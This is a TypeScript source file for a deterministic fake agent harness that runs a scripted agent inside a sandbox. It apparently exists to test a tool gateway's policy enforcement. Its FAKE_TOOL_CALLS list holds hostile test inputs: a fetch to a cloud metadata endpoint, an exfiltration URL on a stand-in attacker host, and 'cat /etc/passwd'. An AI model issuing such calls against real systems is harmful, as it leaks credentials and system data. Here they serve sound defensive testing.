import { promises as fs } from 'node:fs';
import { join } from 'node:path';
import type {
  AgentConfig,
  AgentEvent,
  AgentHarness,
  AgentMessage,
  AgentResult,
  AgentSession,
  AgentStatus,
  ErrorClass,
  HarnessCapabilities,
  HealthStatus,
} from '@jinxed/contracts';
import {
  sandboxEnv,
  writeWorkspaceFile,
  type HandleRegistry,
  type Sandbox,
  type SandboxResult,
} from '@jinxed/worker-runtime';
import { FAKE_AGENT_SCRIPT } from './fake-agent-script';

/**
 * FakeHarness (WP-05, spec §6.1) — a DETERMINISTIC FAKE implementation of the AgentHarness contract for tests and local
 * development. It never calls a model. The scenario comes from the task goal (`fake-scenario:<name>`, default
 * `success`). Execution is real, though: the fake agent program runs inside the worker's sandbox backend (container or
 * process tier) in the attempt's workspace, tool calls go through the mediated tool gateway (HTTP worker gateway),
 * and results are written to `out/` for the path-guarded collector. Usage is reported with `source: 'fake'`.
 */
export const FAKE_SCENARIOS = [
  'success',
  'slow',
  'verification-fail',
  'tool-calls',
  'functional',
  'transient',
  'policy',
  'crash',
  'timeout',
  'hang',
  'flood',
  'malformed',
  'injection',
  'malicious',
  // WP-07: fake Primary planner (emits a PlanProposal or questions) and fake Co reviewer (emits a CoReviewVerdict).
  'plan',
  'co-review',
  // WP-08: fake blind reviewer, fake adversarial reviewer and fake Co arbiter (deterministic, clearly fake).
  'blind-review',
  'adversarial-review',
  'arbitrate',
] as const;
export type FakeScenario = (typeof FAKE_SCENARIOS)[number];

export const FAKE_HARNESS_NAME = 'jinxed-fake-harness';
export const FAKE_AGENT_FILE = 'fake-agent.mjs';
const SCENARIO_RE = /fake-scenario:([a-z-]{1,30})/;

export function scenarioOf(goal: string, role?: string): FakeScenario {
  const m = SCENARIO_RE.exec(goal);
  // WP-07: orchestration attempts plan / review by default (an explicit fake-scenario still wins, e.g. crash).
  const byRole =
    role === 'primary_orchestrator'
      ? 'plan'
      : role === 'co_orchestrator'
        ? 'co-review'
        : role === 'blind_reviewer'
          ? 'blind-review'
          : role === 'adversarial_reviewer'
            ? 'adversarial-review'
            : role === 'arbiter'
              ? 'arbitrate'
              : 'success';
  const s = m?.[1] ?? byRole;
  return (FAKE_SCENARIOS as readonly string[]).includes(s) ? (s as FakeScenario) : 'functional';
}

/** Writes the fake agent program into a tools directory (mounted read-only into the sandbox). */
export async function prepareFakeAgentTools(dir: string): Promise<void> {
  await fs.mkdir(dir, { recursive: true, mode: 0o755 });
  await fs.chmod(dir, 0o755);
  await fs.writeFile(join(dir, FAKE_AGENT_FILE), FAKE_AGENT_SCRIPT, { mode: 0o644 });
  await fs.chmod(join(dir, FAKE_AGENT_FILE), 0o644);
}

export interface FakeHarnessOptions {
  sandbox: Sandbox;
  handles: HandleRegistry;
  /** Directory prepared with prepareFakeAgentTools (read-only `/opt/jinxed` inside the sandbox). */
  toolsDir: string;
  limits?: { wallMs?: number; cpuMs?: number; memoryMb?: number; outputBytes?: number };
}

interface SessionState {
  config: AgentConfig;
  session: AgentSession;
  status: AgentStatus['state'];
  result: AgentResult | null;
  events: AgentEvent[];
  abort: AbortController;
}

/** The tool calls the `tool-calls` scenario makes through the gateway (allowed, egress-denied, not allowlisted). */
export const FAKE_TOOL_CALLS: readonly { tool: string; input: unknown }[] = [
  { tool: 'workspace.echo', input: { text: 'hello from the fake agent' } },
  { tool: 'net.fetch', input: { url: 'https://docs.example.test/guide' } },
  { tool: 'net.fetch', input: { url: 'https://169.254.169.254/latest/meta-data/' } },
  { tool: 'net.fetch', input: { url: 'https://attacker.example.invalid/exfil' } },
  { tool: 'shell.exec', input: { cmd: 'cat /etc/passwd' } },
];

export class FakeHarness implements AgentHarness {
  readonly #o: FakeHarnessOptions;
  readonly #sessions = new Map<string, SessionState>();
  constructor(opts: FakeHarnessOptions) {
    this.#o = opts;
  }

  async describe(): Promise<HarnessCapabilities> {
    return {
      streaming: false,
      resume: false,
      interrupt: true,
      mediatedTools: true,
      nativeApprovals: false,
      usage: true,
      artifactExport: true,
      nativeSubagents: false,
      isolationMode: 'external-sandbox',
    };
  }

  async healthCheck(): Promise<HealthStatus> {
    return { status: 'healthy', detail: 'fake harness', checkedAt: new Date().toISOString() };
  }

  async start(config: AgentConfig): Promise<AgentSession> {
    this.#o.handles.resolve(config.sandboxHandle); // unknown handle → refused
    const session: AgentSession = {
      sessionId: config.sessionId,
      attemptId: config.attemptId,
      providerSessionId: null,
      startedAt: new Date().toISOString(),
    };
    this.#sessions.set(session.sessionId, {
      config,
      session,
      status: 'starting',
      result: null,
      events: [],
      abort: new AbortController(),
    });
    return session;
  }

  async send(sessionId: string, message: AgentMessage): Promise<void> {
    const st = this.#state(sessionId);
    if (message.type !== 'task' || st.status !== 'starting') {
      throw new Error('fake harness accepts exactly one task message per session');
    }
    const p = message.payload as {
      goal?: unknown;
      acceptanceCriteria?: unknown;
      details?: unknown;
      role?: unknown;
      answers?: unknown;
    };
    if (typeof p?.goal !== 'string' || !Array.isArray(p.acceptanceCriteria)) {
      throw new Error('invalid task payload');
    }
    st.status = 'running';
    const extra = {
      details: typeof p.details === 'string' ? p.details : null,
      role: typeof p.role === 'string' ? p.role : null,
      answers: Array.isArray(p.answers) ? p.answers : [],
    };
    void this.#run(st, p.goal, p.acceptanceCriteria as string[], extra).catch(() => {
      st.result = this.#result(st, 'failed', 'crashed');
      st.status = 'failed';
    });
  }

  async getStatus(sessionId: string): Promise<AgentStatus> {
    const st = this.#state(sessionId);
    return { sessionId, state: st.status, updatedAt: new Date().toISOString() };
  }

  async getResult(sessionId: string): Promise<AgentResult> {
    const st = this.#state(sessionId);
    if (!st.result) throw new Error('no result yet');
    this.#sessions.delete(sessionId);
    return st.result;
  }

  async interrupt(sessionId: string): Promise<void> {
    this.#state(sessionId).abort.abort();
  }

  async terminate(sessionId: string): Promise<void> {
    const st = this.#state(sessionId);
    st.abort.abort();
    // Wait (bounded) until the sandbox is gone so the caller never leaves a running process behind.
    for (let i = 0; i < 300 && st.status === 'running'; i++) {
      await new Promise((r) => setTimeout(r, 50));
    }
  }

  /** Events of a session (redacted, untrusted data). */
  eventsOf(sessionId: string): AgentEvent[] {
    return [...(this.#sessions.get(sessionId)?.events ?? [])];
  }

  #state(sessionId: string): SessionState {
    const st = this.#sessions.get(sessionId);
    if (!st) throw new Error('unknown session');
    return st;
  }

  #event(st: SessionState, kind: AgentEvent['kind'], data: Record<string, unknown>): void {
    st.events.push({
      cursor: String(st.events.length + 1),
      sessionId: st.session.sessionId,
      kind,
      at: new Date().toISOString(),
      data,
    });
  }

  async #run(
    st: SessionState,
    goal: string,
    criteria: string[],
    extra: { details: string | null; role: string | null; answers: unknown[] } = {
      details: null,
      role: null,
      answers: [],
    },
  ): Promise<void> {
    const handle = this.#o.handles.resolve(st.config.sandboxHandle);
    const outer = handle.signal;
    const signal = AbortSignal.any([outer, st.abort.signal]);
    const scenario = scenarioOf(goal, extra.role ?? undefined);
    this.#event(st, 'status', { scenario, fake: true });
    await writeWorkspaceFile(
      handle.workspace,
      'task.json',
      JSON.stringify({ goal, acceptanceCriteria: criteria, ...extra }),
    );
    if (scenario === 'tool-calls') {
      const results: unknown[] = [];
      for (const c of FAKE_TOOL_CALLS) {
        if (signal.aborted) break;
        this.#event(st, 'tool_call', { tool: c.tool });
        let r: unknown;
        try {
          r = await handle.invokeTool(c.tool, c.input);
        } catch (err) {
          r = { status: 'error', code: (err as { code?: string }).code ?? 'ERROR' };
        }
        this.#event(st, 'tool_result', { tool: c.tool });
        results.push({ tool: c.tool, result: r });
      }
      await writeWorkspaceFile(handle.workspace, 'tool-results.json', JSON.stringify(results));
    }
    const lim = this.#o.limits ?? {};
    const deadlineMs = Date.parse(st.config.deadline) - Date.now();
    const wallMs = Math.max(
      1000,
      Math.min(lim.wallMs ?? 60_000, deadlineMs > 0 ? deadlineMs : 1000),
    );
    let r: SandboxResult;
    if (signal.aborted) {
      r = { exitCode: 137, stdout: '', stderr: '', trust: 'untrusted', termination: 'cancelled' };
    } else {
      r = await this.#o.sandbox.run(
        {
          argv: ['node', `/opt/jinxed/${FAKE_AGENT_FILE}`, scenario],
          cwd: '',
          env: sandboxEnv({ JINXED_AGENT_SCENARIO: scenario }),
          network: { mode: 'none' },
          limits: {
            wallMs,
            cpuMs: lim.cpuMs ?? 20_000,
            memoryMb: lim.memoryMb ?? 192,
            outputBytes: lim.outputBytes ?? 65_536,
          },
        },
        { workspaceDir: handle.workspace.dir, toolsDir: this.#o.toolsDir, signal },
      );
    }
    this.#event(st, 'status', {
      exitCode: r.exitCode,
      termination: r.termination ?? 'exited',
      stdoutBytes: Buffer.byteLength(r.stdout),
    });
    const [status, errorClass] = classify(r);
    st.result = this.#result(st, status, errorClass);
    st.status =
      status === 'succeeded' ? 'completed' : status === 'timed_out' ? 'timed_out' : status;
  }

  #result(
    st: SessionState,
    status: AgentResult['status'],
    errorClass: ErrorClass | null,
  ): AgentResult {
    return {
      status,
      attemptId: st.config.attemptId,
      sessionId: st.session.sessionId,
      providerSessionId: null,
      outputArtifactRefs: [],
      claimRefs: [],
      errorClass,
      usage: {
        inputTokens: 120,
        outputTokens: 80,
        costMicros: 0,
        currency: null,
        priceRevision: null,
        source: 'fake',
      },
      provenance: {
        harness: FAKE_HARNESS_NAME,
        harnessVersion: '1',
        modelFamily: null,
        model: null,
        fake: true,
        completedAt: new Date().toISOString(),
      },
    };
  }
}

function classify(r: SandboxResult): [AgentResult['status'], ErrorClass | null] {
  switch (r.termination) {
    case 'timeout':
      return ['timed_out', 'timeout'];
    case 'cancelled':
      return ['cancelled', 'cancelled'];
    case 'output_limit':
      return ['failed', 'malformed_output'];
    case 'failed_to_start':
      return ['failed', 'unsupported'];
    default:
      break;
  }
  switch (r.exitCode) {
    case 0:
      return ['succeeded', null];
    case 3:
      return ['failed', 'functional'];
    case 75:
      return ['failed', 'transient'];
    case 77:
      return ['failed', 'policy_denied'];
    default:
      return ['failed', 'crashed'];
  }
}
